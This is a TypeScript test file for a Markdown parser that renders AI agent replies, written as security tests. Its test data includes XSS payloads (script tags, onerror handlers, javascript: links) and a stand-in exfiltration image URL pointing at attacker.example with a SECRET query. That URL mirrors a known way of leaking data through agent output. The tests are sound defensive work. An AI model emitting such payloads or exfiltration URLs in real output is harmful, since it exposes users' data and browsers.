import { readFileSync } from 'node:fs';
import path from 'node:path';
import vm from 'node:vm';
import { describe, expect, it } from 'vitest';

// Load the browser script exactly as shipped.
const sandbox: { module: { exports: Record<string, unknown> } } = { module: { exports: {} } };
vm.runInNewContext(readFileSync(path.resolve(import.meta.dirname, '../public/markdown.js'), 'utf8'), sandbox);
// eslint-disable-next-line @typescript-eslint/no-explicit-any -- untyped browser module
type Node = any;
const md = sandbox.module.exports as { parse: (s: string) => Node[]; parseInline: (s: string) => Node[] };

const flatten = (nodes: Node[]): Node[] => nodes.flatMap((n) => [n, ...flatten(n.children ?? []), ...flatten((n.items ?? []).flat()), ...flatten((n.rows ?? []).flat(2)), ...flatten((n.header ?? []).flat())]);

describe('agent reply Markdown parser', () => {
  it('parses the common structures', () => {
    const tree = md.parse('## Summary\n\n**Three** customers:\n\n- Acme\n- Globex\n  - nested\n\n1. one\n2. two\n\n```json\n{"a":1}\n```\n\n| id | plan |\n|---|--:|\n| 1 | pro |\n\n> note\n\n---');
    expect(tree.map((b) => b.type)).toEqual(['heading', 'paragraph', 'list', 'list', 'code', 'table', 'quote', 'hr']);
    expect(tree[2].items[1][1]).toMatchObject({ type: 'list' }); // nested list
    expect(tree[3]).toMatchObject({ ordered: true, start: 1 });
    expect(tree[4]).toMatchObject({ lang: 'json', text: '{"a":1}' });
    expect(tree[5].align).toEqual(['left', 'right']);
  });

  it('never turns HTML into anything but text', () => {
    const nodes = flatten(md.parse('<script>alert(1)</script> <img src=x onerror=alert(1)>'));
    expect(nodes.every((n) => ['paragraph', 'text'].includes(n.type))).toBe(true);
    expect(nodes.find((n) => n.type === 'text').text).toContain('<script>');
  });

  it('only links http(s) and mailto URLs', () => {
    const types = (s: string) => flatten(md.parseInline(s)).map((n) => n.type);
    expect(types('[ok](https://example.com)')).toContain('link');
    expect(types('[x](javascript:alert(1))')).not.toContain('link');
    expect(types('[x](data:text/html,hi)')).not.toContain('link');
    expect(types('[x](vbscript:msgbox)')).not.toContain('link');
  });

  it('keeps images as inert placeholders (no auto-loaded exfiltration URLs)', () => {
    const [node] = md.parseInline('![chart](https://attacker.example/log?d=SECRET)');
    expect(node).toMatchObject({ type: 'image', alt: 'chart' });
  });

  it('does not treat snake_case as emphasis', () => {
    expect(md.parseInline('use read_file and fetch_url')).toEqual([{ type: 'text', text: 'use read_file and fetch_url' }]);
  });

  it('copes with huge or pathological input quickly', () => {
    const started = Date.now();
    md.parse('*'.repeat(20000) + '_'.repeat(20000));
    md.parse('[' .repeat(5000) + '('.repeat(5000));
    expect(Date.now() - started).toBeLessThan(2000);
  });
});
